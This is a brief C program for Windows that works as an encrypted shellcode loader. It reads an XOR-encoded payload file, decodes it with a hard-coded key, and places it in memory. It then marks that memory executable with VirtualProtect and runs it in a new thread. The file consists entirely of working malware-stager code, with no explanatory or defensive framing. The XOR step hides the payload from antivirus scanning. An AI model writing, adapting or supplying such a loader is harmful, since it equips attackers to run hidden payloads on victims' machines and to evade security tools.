#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

// XOR key
#define XOR_KEY "Google"

int main(void) {
    // Read the payload from the file
    HANDLE hFile = CreateFileA("shellcode.bin_encrypted.bin", GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    // Get file size
    DWORD fileSize = GetFileSize(hFile, NULL);

    // Allocate buffer for payload
    char* buffer = (char*)malloc(fileSize);

    // Read file into buffer
    DWORD bytesRead;
    ReadFile(hFile, buffer, fileSize, &bytesRead, NULL);

    // Close the file
    CloseHandle(hFile);

    // Decrypt the payload using XOR
    size_t key_len = strlen(XOR_KEY);
    for (size_t i = 0; i < fileSize; i++) {
        buffer[i] ^= XOR_KEY[i % key_len];
    }

    // Allocate memory and copy the payload
    void* memory_buffer = VirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    memcpy(memory_buffer, buffer, fileSize);

    // Change memory protection to RX
    DWORD oldProtect;
    VirtualProtect(memory_buffer, fileSize, PAGE_EXECUTE_READ, &oldProtect);

    // Create a thread to execute the payload
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)memory_buffer, NULL, 0, NULL);

    // Wait for the thread to finish execution
    WaitForSingleObject(hThread, INFINITE);

    // Clean up
    CloseHandle(hThread);
    VirtualFree(memory_buffer, 0, MEM_RELEASE);
    free(buffer);

    return 0;
}